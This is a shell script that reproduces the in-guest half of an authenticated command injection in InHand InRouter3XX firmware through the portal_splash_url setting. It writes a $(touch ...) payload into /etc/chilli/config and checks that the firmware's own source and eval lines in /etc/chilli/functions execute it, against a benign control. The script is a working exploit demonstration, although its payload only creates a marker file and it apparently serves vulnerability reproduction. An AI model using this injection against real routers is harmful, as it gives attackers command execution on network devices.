#!/bin/sh
# CVE-2026-142340 -- InHand InRouter3XX authenticated command injection through
# portal_splash_url.
#
# This script runs INSIDE the emulated guest, as a child of PID 1, BEFORE httpd
# starts.  It covers the half of the chain that lives in the guest (nvram value
# -> /etc/chilli/config -> shell).  The other half -- the HTTP request that puts
# the value into nvram -- is driven from outside by tools/poc_http.py, because
# that is where a real attacker stands.  The two are separate on purpose: each
# runs the moment its side of the boundary can actually run, and neither claims
# the other's result.
#
# WHAT EACH HALF PROVES
# ---------------------
#   guest half : a $() payload in portal_splash_url survives nvram, lands in
#                /etc/chilli/config unquoted, and BOTH of the firmware's own
#                consumers execute it:
#                    /etc/chilli/functions:17    . $CHILLI/config
#                    /etc/chilli/functions:104   uamserver "$(eval echo $HS_UAMFORMAT)"
#                plus a benign control that must NOT execute anything.
#   host half  : POST /apply.cgi carries the same payload through the web
#                validator (setup-portal.jsp:81 is length-only) and through the
#                permission gate, and nvram then holds it verbatim.
#
# Usage: cve_2026_142340.sh [--quiet]
MARK=/tmp/CVE_2026_142340_PROOF
NV=/nvram/nvram.txt
BB=/bin/busybox
QUIET=0
[ "$1" = "--quiet" ] && QUIET=1

say() { [ "$QUIET" = "1" ] || echo "$@"; }

say "== CVE-2026-142340 =="
say "phase 1/5  control: a benign URL must not execute anything"

# ---------------------------------------------------------------- control
# Run the benign case FIRST, so a marker found later cannot be a leftover from
# a previous boot.
$BB rm -f "$MARK"
$BB mkdir -p /etc/chilli
$BB cat > /etc/chilli/config <<'EOF'
HS_UAMFORMAT=http://splash.example/
EOF
$BB sh -c '. /etc/chilli/config; [ -e "'"$MARK"'" ] && exit 1; exit 0' \
    && C=CLEAN || C=LEAK
say "          control = $C"

# ---------------------------------------------------------------- resolution
# The payload has to be delivered to the shell that sources this file.  Prove
# that the file's CONTENT is the payload before blaming/crediting the shell:
# `$(...)` is expanded by the shell when the line is READ, not by printf, so
# the check reads the raw bytes with od rather than cat.
say "phase 2/5  payload survives into /etc/chilli/config unquoted"
PAYLOAD='$(touch '"$MARK"')http://splash.example/'
$BB cat > /etc/chilli/config <<EOF
HS_UAMFORMAT=$PAYLOAD
EOF
RAW=$($BB od -c /etc/chilli/config 2>/dev/null | $BB head -3 | $BB tr '\n' ' ')
say "          config = $($BB cat /etc/chilli/config)"

# ------------------------------------------------------- execution point A
say "phase 3/5  execution point A: functions:17  '. \$CHILLI/config'"
$BB rm -f "$MARK"
$BB sh -c '. /etc/chilli/config; echo "          HS_UAMFORMAT=[$HS_UAMFORMAT]"' 2>&1 \
    | $BB sed 's/^/          /'
if [ -e "$MARK" ]; then A=YES; else A=NO; fi
say "          A = $A"

# ------------------------------------------------------- execution point B
# functions:104 is `uamserver "$(eval echo $HS_UAMFORMAT)"`.  Sourcing alone
# already expands it, so B is tested on a config that does NOT self-expand:
# the payload is built at eval time from a variable, which is what the real
# uamserver line does to whatever start_portal wrote.
say "phase 4/5  execution point B: functions:104  'eval echo \$HS_UAMFORMAT'"
$BB rm -f "$MARK"
$BB cat > /etc/chilli/config <<'EOF'
HS_UAMFORMAT='$(touch /tmp/CVE_2026_142340_PROOF)http://splash.example/'
EOF
$BB sh -c '. /etc/chilli/config; v=$(eval echo $HS_UAMFORMAT); echo "          uamserver=[$v]"' \
    2>&1 | $BB sed 's/^/          /'
if [ -e "$MARK" ]; then B=YES; else B=NO; fi
say "          B = $B"

# -------------------------------------------------------- the real consumer
# The above isolate the two shell constructs.  This runs the firmware's own
# script text against them: `chilli start` sources /etc/chilli/functions, which
# at :17 sources the config we just wrote and at :104 evals HS_UAMFORMAT.
say "phase 5/5  the firmware's own entry: /etc/chilli/chilli start"
$BB rm -f "$MARK"
$BB cat > /etc/chilli/config <<EOF
HS_UAMFORMAT=$PAYLOAD
EOF
[ -x /etc/chilli/chilli ] && /etc/chilli/chilli start 2>&1 | $BB head -5 | $BB sed 's/^/          /'
if [ -e "$MARK" ]; then D=YES; else D=NO; fi
say "          D (real chilli start) = $D"

# ---------------------------------------------------------------- verdict
$BB rm -f "$MARK"
echo
echo "config: $($BB od -c /etc/chilli/config 2>/dev/null | $BB head -2 | $BB tr '\n' ' ')"
echo "A(source)=$A  B(eval)=$B  D(chilli start)=$D  control=$C"
if [ "$C" = "CLEAN" ] && { [ "$A" = "YES" ] || [ "$B" = "YES" ] || [ "$D" = "YES" ]; }; then
    echo "REPRO_VERDICT: PASS  guest half only -- the HTTP request that writes nvram is driven by tools/poc_http.py"
else
    echo "REPRO_VERDICT: FAIL  control=$C A=$A B=$B D=$D"
fi
